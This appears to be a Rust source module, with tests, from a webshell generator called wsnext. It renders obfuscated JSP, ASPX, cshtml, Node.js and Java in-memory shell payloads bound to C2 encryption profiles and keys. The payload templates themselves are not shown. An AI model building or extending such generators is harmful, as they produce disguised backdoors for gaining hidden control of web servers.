use std::collections::HashMap;
use std::fs;
use std::path::{Component, Path, PathBuf};

use ws_core::{Result, WsError};

use crate::patch::{patch_java_class_utf8, patch_text_bytes};
use crate::template::{find_unresolved_placeholders, render_template, Vars};

#[derive(Debug, Clone, Default)]
pub struct GenerateRequest {
    /// Registered template name.
    pub template: String,
    /// Placeholder -> value replacements (applied by type: Java CP / .NET UTF-16 / UTF-8 text).
    pub replacements: Vec<(String, String)>,
    pub filename: Option<String>,
}

#[derive(Debug, Clone, PartialEq, Eq)]
pub struct GenerateOutput {
    pub bytes: Vec<u8>,
    pub filename: String,
    pub warnings: Vec<String>,
    /// Extra generation metadata shown in the UI (label, value), e.g. memshell
    /// request path, component name, trigger header and runtime key.
    pub info: Vec<(String, String)>,
}

/// Template registry + generation pipeline (`template -> binary patch -> output`).
#[derive(Default)]
pub struct GeneratorService {
    templates: HashMap<String, Vec<u8>>,
}

impl GeneratorService {
    pub fn new() -> Self {
        Self::default()
    }

    pub fn register_template(&mut self, name: impl Into<String>, bytes: impl Into<Vec<u8>>) {
        self.templates.insert(name.into(), bytes.into());
    }

    /// Recursively load template files from `root`, registering each file's raw bytes under
    /// its forward-slash relative path (e.g. `wsnext/java/payload.tpl`).
    ///
    /// `.gitkeep` placeholder files and empty directories are ignored.
    /// Returns [`WsError::NotFound`] if `root` does not exist.
    pub fn load_templates_dir(&mut self, root: &Path) -> Result<usize> {
        if !root.exists() {
            return Err(WsError::NotFound(format!(
                "templates directory not found: {}",
                root.display()
            )));
        }
        if !root.is_dir() {
            return Err(WsError::Generator(format!(
                "templates path is not a directory: {}",
                root.display()
            )));
        }
        self.load_dir_recursive(root, root)
    }

    /// Load all templates from the workspace `assets/templates` directory.
    ///
    /// The built-in payload template is compiled into the binary so a standalone
    /// executable works without the source tree; any extra files under the workspace
    /// `assets/templates` directory are loaded best-effort on top (for development).
    pub fn load_workspace_assets() -> Result<Self> {
        let mut svc = Self::new();
        svc.register_template(
            "wsnext/java/payload.tpl",
            include_bytes!("../../../assets/templates/wsnext/java/payload.tpl").to_vec(),
        );
        svc.register_template(
            "wsnext/csharp/payload.tpl",
            include_bytes!("../../../assets/templates/wsnext/csharp/payload.tpl").to_vec(),
        );
        svc.register_template(
            "wsnext/net_core/payload.tpl",
            include_bytes!("../../../assets/templates/wsnext/net_core/payload.tpl").to_vec(),
        );
        svc.register_template(
            "wsnext/java/memshell/payload.tpl",
            include_bytes!("../../../assets/templates/wsnext/java/memshell/payload.tpl").to_vec(),
        );
        svc.register_template(
            "wsnext/nodejs/payload.tpl",
            include_bytes!("../../../assets/templates/wsnext/nodejs/payload.tpl").to_vec(),
        );
        let root = Path::new(env!("CARGO_MANIFEST_DIR"))
            .join("..")
            .join("..")
            .join("assets")
            .join("templates");
        if root.is_dir() {
            let _ = svc.load_templates_dir(&root);
        }
        Ok(svc)
    }

    fn load_dir_recursive(&mut self, root: &Path, dir: &Path) -> Result<usize> {
        let mut entries: Vec<PathBuf> = fs::read_dir(dir)?
            .map(|entry| entry.map(|e| e.path()))
            .collect::<std::io::Result<Vec<_>>>()?;
        entries.sort();

        let mut count = 0usize;
        for path in entries {
            if path.is_dir() {
                count += self.load_dir_recursive(root, &path)?;
            } else if path.is_file() {
                if path.file_name().and_then(|n| n.to_str()) == Some(".gitkeep") {
                    continue;
                }
                let rel = path.strip_prefix(root).map_err(|e| {
                    WsError::Generator(format!(
                        "failed to compute relative template path for {}: {e}",
                        path.display()
                    ))
                })?;
                let name = rel
                    .components()
                    .filter_map(|c| match c {
                        Component::Normal(part) => Some(part.to_string_lossy().into_owned()),
                        _ => None,
                    })
                    .collect::<Vec<_>>()
                    .join("/");
                if name.is_empty() {
                    continue;
                }
                let bytes = fs::read(&path)?;
                self.register_template(name, bytes);
                count += 1;
            }
        }
        Ok(count)
    }

    pub fn template_names(&self) -> Vec<&str> {
        let mut v: Vec<&str> = self.templates.keys().map(String::as_str).collect();
        v.sort_unstable();
        v
    }

    pub fn get_template(&self, name: &str) -> Result<&[u8]> {
        self.templates
            .get(name)
            .map(Vec::as_slice)
            .ok_or_else(|| WsError::NotFound(format!("template not found: {name}")))
    }

    /// Render a UTF-8 text template with `{{name}}` placeholders.
    pub fn render_text_template(&self, name: &str, vars: &Vars) -> Result<String> {
        let tpl = self.get_template(name)?;
        let text = std::str::from_utf8(tpl)
            .map_err(|_| WsError::Generator(format!("template {name} is not UTF-8 text")))?;
        Ok(render_template(text, vars))
    }

    /// Generate a self-contained wsnext payload bound to `req_chain`/`resp_chain`
    /// (raw-body channel). Chain crypto methods and channel code are emitted inline
    /// and the compiled runtime + modules are embedded in the payload.
    #[allow(clippy::too_many_arguments)]
    pub fn generate_wsnext_payload(
        &self,
        container: &str,
        req_chain: &str,
        resp_chain: &str,
        key: &str,
        bind_key: &str,
        runtime_key: &str,
        obfuscate: bool,
        processor: Option<&str>,
        csharp_obfuscate: Option<&crate::obfuscate::CSharpObfuscateOptions>,
        filename: Option<&str>,
    ) -> Result<GenerateOutput> {
        if is_netcore_container(container) {
            return crate::wsnext_netcore::render_netcore_payload(
                None,
                req_chain,
                resp_chain,
                key,
                bind_key,
                csharp_obfuscate,
                filename,
            );
        }
        if is_csharp_container(container) {
            return crate::wsnext_csharp::render_csharp_payload_with_options(
                container,
                None,
                req_chain,
                resp_chain,
                key,
                bind_key,
                csharp_obfuscate,
                filename,
            );
        }
        if is_nodejs_container(container) {
            return crate::wsnext_nodejs::render_nodejs_payload(
                None, req_chain, resp_chain, key, bind_key, filename,
            );
        }
        let runtime_key = effective_runtime_key(runtime_key);
        let vars = crate::wsnext_c2::build_simple_vars(
            req_chain,
            resp_chain,
            key,
            bind_key,
            &runtime_key,
        )?;
        self.render_wsnext_payload(container, &vars, obfuscate, processor, filename)
    }

    /// Generate a self-developed wsnext payload bound to a `C2Profile`: chain step
    /// crypto methods, key variables, request-channel extraction and response
    /// wrapping are generated inline from the profile (self-developed template codegen).
    #[allow(clippy::too_many_arguments)]
    pub fn generate_wsnext_payload_profile(
        &self,
        container: &str,
        profile: &ws_traffic::C2Profile,
        user_key: &str,
        user_bind_key: &str,
        runtime_key: &str,
        obfuscate: bool,
        processor: Option<&str>,
        csharp_obfuscate: Option<&crate::obfuscate::CSharpObfuscateOptions>,
        filename: Option<&str>,
    ) -> Result<GenerateOutput> {
        if is_netcore_container(container) {
            return crate::wsnext_netcore::render_netcore_payload(
                Some(profile),
                "",
                "",
                user_key,
                user_bind_key,
                csharp_obfuscate,
                filename,
            );
        }
        if is_csharp_container(container) {
            return crate::wsnext_csharp::render_csharp_payload_with_options(
                container,
                Some(profile),
                "",
                "",
                user_key,
                user_bind_key,
                csharp_obfuscate,
                filename,
            );
        }
        if is_nodejs_container(container) {
            return crate::wsnext_nodejs::render_nodejs_payload(
                Some(profile),
                "",
                "",
                user_key,
                user_bind_key,
                filename,
            );
        }
        let runtime_key = effective_runtime_key(runtime_key);
        let vars =
            crate::wsnext_c2::build_profile_vars(profile, user_key, user_bind_key, &runtime_key)?;
        self.render_wsnext_payload(container, &vars, obfuscate, processor, filename)
    }

    fn render_wsnext_payload(
        &self,
        container: &str,
        vars: &Vars,
        obfuscate: bool,
        processor: Option<&str>,
        filename: Option<&str>,
    ) -> Result<GenerateOutput> {
        let ext = container
            .trim()
            .trim_start_matches('.')
            .to_ascii_lowercase();
        let template_key = "wsnext/java/payload.tpl".to_string();
        let mut rendered = self.render_text_template(&template_key, vars)?;
        let unresolved = find_unresolved_placeholders(&rendered);
        if !unresolved.is_empty() {
            return Err(WsError::Generator(format!(
                "unresolved placeholders in {template_key}: {}",
                unresolved.join(", ")
            )));
        }
        if obfuscate && ext == "jsp" {
            rendered = crate::obfuscate::obfuscate_java(&rendered);
        }
        let mut bytes = rendered.into_bytes();
        let out_name = filename
            .map(str::to_string)
            .unwrap_or_else(|| format!("server.{ext}"));
        let out_ext = out_name
            .rsplit('.')
            .next()
            .unwrap_or(&ext)
            .to_ascii_lowercase();
        let proc_norm = processor
            .map(str::trim)
            .unwrap_or("none")
            .to_ascii_lowercase();
        if proc_norm.is_empty() || proc_norm == "none" || proc_norm == "auto" {
            if out_ext == "jspx" {
                bytes = crate::processor::jsp_obfuscate::convert_jsp_to_jspx_plain(&bytes)?;
            }
        } else if let Some(p) = crate::processor::find_processor(&proc_norm, &out_ext) {
            bytes = p.process(&bytes, &out_ext)?;
        } else {
            return Err(WsError::Generator(format!(
                "unknown processor: {proc_norm}"
            )));
        }
        Ok(GenerateOutput {
            bytes,
            filename: out_name,
            warnings: Vec::new(),
            info: Vec::new(),
        })
    }

    /// Generate from a registered template, applying type-aware placeholder patching.
    pub fn generate_bytes(&self, name: &str, replacements: &[(String, String)]) -> Result<Vec<u8>> {
        let tpl = self.get_template(name)?;
        let refs: Vec<(&str, &str)> = replacements
            .iter()
            .map(|(a, b)| (a.as_str(), b.as_str()))
            .collect();
        if tpl.starts_with(&[0xCA, 0xFE, 0xBA, 0xBE]) {
            let mut cls = tpl.to_vec();
            patch_java_class_utf8(&mut cls, &refs)?;
            Ok(cls)
        } else {
            patch_text_bytes(tpl, &refs)
        }
    }

    /// Generate and then run a named processor over the produced bytes.
    pub fn generate_with_processor(
        &self,
        req: &GenerateRequest,
        processor: &str,
    ) -> Result<GenerateOutput> {
        let mut out = self.generate(req)?;
        let ext = out.filename.rsplit('.').next().unwrap_or("").to_string();
        if let Some(p) = crate::processor::find_processor(processor, &ext) {
            out.bytes = p.process(&out.bytes, &ext)?;
        }
        Ok(out)
    }

    pub fn generate(&self, req: &GenerateRequest) -> Result<GenerateOutput> {
        let bytes = self.generate_bytes(&req.template, &req.replacements)?;
        let filename = req.filename.clone().unwrap_or_else(|| {
            req.template
                .rsplit('/')
                .next()
                .unwrap_or("output.bin")
                .to_string()
        });
        Ok(GenerateOutput {
            bytes,
            filename,
            warnings: Vec::new(),
            info: Vec::new(),
        })
    }
}

fn is_nodejs_container(container: &str) -> bool {
    matches!(
        container
            .trim()
            .trim_start_matches('.')
            .to_ascii_lowercase()
            .as_str(),
        "js" | "nodejs" | "node"
    )
}

fn is_csharp_container(container: &str) -> bool {
    matches!(
        container
            .trim()
            .trim_start_matches('.')
            .to_ascii_lowercase()
            .as_str(),
        "aspx" | "ashx" | "asmx" | "soap"
    )
}

fn is_netcore_container(container: &str) -> bool {
    container
        .trim()
        .trim_start_matches('.')
        .eq_ignore_ascii_case("cshtml")
}

fn effective_runtime_key(runtime_key: &str) -> String {
    runtime_key.trim().to_string()
}

#[cfg(test)]
mod tests {
    use super::*;

    fn build_class(utf8_entries: &[&str]) -> Vec<u8> {
        let mut out = vec![0xCA, 0xFE, 0xBA, 0xBE, 0x00, 0x00, 0x00, 0x34];
        out.extend_from_slice(&((utf8_entries.len() + 1) as u16).to_be_bytes());
        for e in utf8_entries {
            out.push(1u8);
            out.extend_from_slice(&(e.len() as u16).to_be_bytes());
            out.extend_from_slice(e.as_bytes());
        }
        out
    }

    #[test]
    fn generate_text_and_class_patch() {
        let mut svc = GeneratorService::new();
        svc.register_template(
            "server.jsp",
            "<% String runtimeKey = \"{{runtimekey}}\"; key={{key}} %>"
                .as_bytes()
                .to_vec(),
        );
        svc.register_template(
            "loader.class",
            build_class(&["wsnext-bind-key!", "689d8c242be5f6f0"]),
        );

        let vars = Vars::with_core_keys("0123456789abcdef", "bindpass", "RK");
        let text = svc.render_text_template("server.jsp", &vars).unwrap();
        assert_eq!(
            text,
            "<% String runtimeKey = \"RK\"; key=0123456789abcdef %>"
        );

        let req = GenerateRequest {
            template: "loader.class".into(),
            replacements: vec![
                ("wsnext-bind-key!".into(), "0123456789abcdef".into()),
                ("689d8c242be5f6f0".into(), "fedcba9876543210".into()),
            ],
            filename: Some("x.jsp".into()),
        };
        let out = svc.generate(&req).unwrap();
        assert_eq!(out.filename, "x.jsp");
        assert!(out.bytes.starts_with(&[0xCA, 0xFE, 0xBA, 0xBE]));
        assert!(out.bytes.windows(16).any(|w| w == b"0123456789abcdef"));
        assert!(out.bytes.windows(16).any(|w| w == b"fedcba9876543210"));

        assert!(svc.generate_bytes("missing", &[]).is_err());
        assert_eq!(svc.template_names(), vec!["loader.class", "server.jsp"]);

        let req = GenerateRequest {
            template: "server.jsp".into(),
            replacements: vec![("{{runtimekey}}".into(), "RK".into())],
            filename: Some("shell.jsp".into()),
        };
        let processed = svc.generate_with_processor(&req, "jsp_escapes").unwrap();
        let text = String::from_utf8(processed.bytes).unwrap();
        assert!(text.starts_with("<jsp:root"));
    }

    fn temp_dir(prefix: &str) -> PathBuf {
        use std::sync::atomic::{AtomicU64, Ordering};
        static COUNTER: AtomicU64 = AtomicU64::new(0);
        let seq = COUNTER.fetch_add(1, Ordering::Relaxed);
        let nanos = std::time::SystemTime::now()
            .duration_since(std::time::UNIX_EPOCH)
            .unwrap()
            .as_nanos();
        let dir =
            std::env::temp_dir().join(format!("{prefix}_{}_{}_{}", std::process::id(), nanos, seq));
        fs::create_dir_all(&dir).unwrap();
        dir
    }

    #[test]
    fn load_workspace_assets_loads_self_developed_template_and_renders() {
        let svc = GeneratorService::load_workspace_assets().unwrap();
        let names = svc.template_names();
        assert_eq!(
            names,
            vec![
                "wsnext/csharp/payload.tpl",
                "wsnext/java/memshell/payload.tpl",
                "wsnext/java/payload.tpl",
                "wsnext/net_core/payload.tpl",
                "wsnext/nodejs/payload.tpl"
            ]
        );
        let vars = Vars::with_core_keys("0123456789abcdef", "bindpass", "RK_TEST")
            .set("globalCode", "// global")
            .set("requestChannel", "// req")
            .set("requestDecryptionChain", "// dec")
            .set("runtimeBootstrap", "// boot")
            .set("responseEncryptionChain", "// enc")
            .set("responseChannel", "// resp");
        let rendered = svc
            .render_text_template("wsnext/java/payload.tpl", &vars)
            .unwrap();
        assert!(rendered.contains("// global"));
        assert!(rendered.contains("// boot"));
        assert!(!rendered.contains("{{"));
    }

    #[test]
    fn load_templates_dir_recursive_ignores_gitkeep_and_missing_returns_not_found() {
        let root = temp_dir("ws_generator_templates");
        let nested = root.join("java").join("mini");
        let decode = nested.join("decode");
        let empty = root.join("empty_runtime").join("sub");
        fs::create_dir_all(&decode).unwrap();
        fs::create_dir_all(&empty).unwrap();

        fs::write(root.join(".gitkeep"), b"").unwrap();
        fs::write(nested.join(".gitkeep"), b"").unwrap();
        fs::write(nested.join("server.jsp"), b"<% String k = \"{{key}}\"; %>").unwrap();
        fs::write(decode.join("xor.template"), b"xor-body").unwrap();

        let mut svc = GeneratorService::new();
        let loaded = svc.load_templates_dir(&root).unwrap();
        assert_eq!(loaded, 2);
        assert_eq!(
            svc.template_names(),
            vec!["java/mini/decode/xor.template", "java/mini/server.jsp"]
        );
        assert_eq!(
            svc.get_template("java/mini/decode/xor.template").unwrap(),
            b"xor-body"
        );

        let missing = root.join("does_not_exist");
        let err = svc.load_templates_dir(&missing).unwrap_err();
        assert!(
            matches!(err, WsError::NotFound(_)),
            "unexpected err: {err:?}"
        );

        let _ = fs::remove_dir_all(&root);
    }
}
